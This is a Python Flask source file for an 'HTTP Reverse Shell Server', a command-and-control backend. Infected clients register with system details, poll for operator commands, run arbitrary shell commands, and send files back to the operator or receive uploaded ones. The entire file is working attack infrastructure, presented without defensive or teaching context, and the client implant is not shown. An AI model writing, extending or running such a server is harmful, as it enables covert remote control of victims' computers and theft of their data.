from flask import Flask, request, jsonify
import base64
import threading
import queue
import time
import logging

app = Flask(__name__)

# Store for command queue and results
sessions = {}

class Session:
    def __init__(self, session_id):
        self.session_id = session_id
        self.command_queue = queue.Queue()
        self.result_queue = queue.Queue()
        self.last_seen = time.time()
        self.info = {}

@app.route('/register', methods=['POST'])
def register():
    """Client registers and sends system info"""
    data = request.json
    session_id = data.get('session_id')
    
    if session_id not in sessions:
        sessions[session_id] = Session(session_id)
    
    session = sessions[session_id]
    session.info = data.get('info', {})
    session.last_seen = time.time()
    
    print(f"\n[+] New client: {session_id}")
    print(f"    OS: {session.info.get('os', 'Unknown')}")
    print(f"    User: {session.info.get('user', 'Unknown')}")
    print(f"    CWD: {session.info.get('cwd', 'Unknown')}\n")
    
    return jsonify({'status': 'registered'})

@app.route('/poll', methods=['POST'])
def poll():
    """Client polls for commands"""
    data = request.json
    session_id = data.get('session_id')
    
    if session_id not in sessions:
        return jsonify({'error': 'not registered'}), 404
    
    session = sessions[session_id]
    session.last_seen = time.time()
    
    # Check if there's a command waiting
    try:
        command = session.command_queue.get_nowait()
        return jsonify({'command': command})
    except queue.Empty:
        return jsonify({'command': None})

@app.route('/result', methods=['POST'])
def result():
    """Client sends command result"""
    data = request.json
    session_id = data.get('session_id')
    output = data.get('output', '')
    error = data.get('error', '')
    
    if session_id not in sessions:
        return jsonify({'error': 'not registered'}), 404
    
    session = sessions[session_id]
    session.last_seen = time.time()
    
    # Store result
    result_data = {
        'output': output,
        'error': error
    }
    session.result_queue.put(result_data)
    
    return jsonify({'status': 'received'})

@app.route('/upload', methods=['POST'])
def upload():
    """Server uploads file to client"""
    data = request.json
    session_id = data.get('session_id')
    
    if session_id not in sessions:
        return jsonify({'error': 'not registered'}), 404
    
    # Return file data to client
    file_data = data.get('file_data')
    filename = data.get('filename')
    
    return jsonify({
        'filename': filename,
        'data': file_data
    })

@app.route('/download', methods=['POST'])
def download():
    """Client uploads file to server"""
    data = request.json
    session_id = data.get('session_id')
    filename = data.get('filename')
    file_data = data.get('data')
    
    if session_id not in sessions:
        return jsonify({'error': 'not registered'}), 404
    
    # Decode and save file
    try:
        file_bytes = base64.b64decode(file_data)
        with open(filename, 'wb') as f:
            f.write(file_bytes)
        print(f"[+] File downloaded: {filename} ({len(file_bytes)} bytes)")
        return jsonify({'status': 'success'})
    except Exception as e:
        print(f"[!] Download error: {e}")
        return jsonify({'error': str(e)}), 500

def list_sessions():
    """List active sessions"""
    print("\n[*] Active Sessions:")
    print("-" * 60)
    current_time = time.time()
    
    if not sessions:
        print("No active sessions")
    else:
        for sid, session in sessions.items():
            age = int(current_time - session.last_seen)
            status = "ACTIVE" if age < 30 else "STALE"
            print(f"  [{status}] {sid}")
            print(f"         OS: {session.info.get('os', 'Unknown')}")
            print(f"         User: {session.info.get('user', 'Unknown')}")
            print(f"         Last seen: {age}s ago")
    print("-" * 60 + "\n")

def interactive_shell(session_id):
    """Interactive shell for a specific session"""
    if session_id not in sessions:
        print(f"[!] Session not found: {session_id}")
        return
    
    session = sessions[session_id]
    print(f"\n[*] Interactive shell with {session_id}")
    print("[*] Commands: exit, upload <file>, download <file>\n")
    
    while True:
        try:
            command = input(f"{session_id}> ").strip()
            
            if not command:
                continue
            
            if command.lower() in ['exit', 'quit']:
                break
            
            # Handle upload (server -> client)
            if command.startswith('upload '):
                filepath = command[7:].strip()
                try:
                    with open(filepath, 'rb') as f:
                        file_data = base64.b64encode(f.read()).decode('utf-8')
                    
                    upload_cmd = {
                        'type': 'upload',
                        'filename': filepath.split('/')[-1],
                        'data': file_data
                    }
                    session.command_queue.put(upload_cmd)
                    print(f"[*] Upload queued: {filepath}")
                except Exception as e:
                    print(f"[!] Upload error: {e}")
                continue
            
            # Handle download (client -> server)
            if command.startswith('download '):
                remote_path = command[9:].strip()
                download_cmd = {
                    'type': 'download',
                    'path': remote_path
                }
                session.command_queue.put(download_cmd)
                print(f"[*] Download queued: {remote_path}")
                
                # Wait for result
                try:
                    result = session.result_queue.get(timeout=10)
                    if result.get('error'):
                        print(f"[!] Error: {result['error']}")
                    else:
                        print(f"[+] Download complete")
                except queue.Empty:
                    print("[!] Download timeout")
                continue
            
            # Regular command
            session.command_queue.put({'type': 'exec', 'cmd': command})
            
            # Wait for result
            try:
                result = session.result_queue.get(timeout=10)
                
                output = result.get('output', '')
                error = result.get('error', '')
                
                if output:
                    print(output, end='')
                if error:
                    print(error, end='')
                    
            except queue.Empty:
                print("[!] Command timeout (no response)")
                
        except KeyboardInterrupt:
            print("\n[*] Exiting shell...")
            break
        except Exception as e:
            print(f"[!] Error: {e}")
            break

def command_interface():
    """Command interface to manage sessions"""
    print("\n[*] HTTP Reverse Shell Server")
    print("[*] Commands: list, shell <session_id>, exit\n")
    
    while True:
        try:
            cmd = input("server> ").strip()
            
            if not cmd:
                continue
            
            if cmd == 'list':
                list_sessions()
            
            elif cmd.startswith('shell '):
                session_id = cmd[6:].strip()
                interactive_shell(session_id)
            
            elif cmd in ['exit', 'quit']:
                print("[*] Shutting down...")
                break
            
            else:
                print("[!] Unknown command. Use: list, shell <id>, exit")
                
        except KeyboardInterrupt:
            print("\n[*] Use 'exit' to quit")
        except Exception as e:
            print(f"[!] Error: {e}")

if __name__ == '__main__':
    # Disable Flask's default logging
    log = logging.getLogger('werkzeug')
    log.setLevel(logging.ERROR)  # Only show errors
    # Start Flask in background thread
    server_thread = threading.Thread(
        target=lambda: app.run(host='0.0.0.0', port=8080, debug=False, use_reloader=False),
        daemon=True
    )
    server_thread.start()
    
    print("[*] HTTP Server started on http://0.0.0.0:8080")
    time.sleep(1)  # Give server time to start
    
    # Start command interface
    command_interface()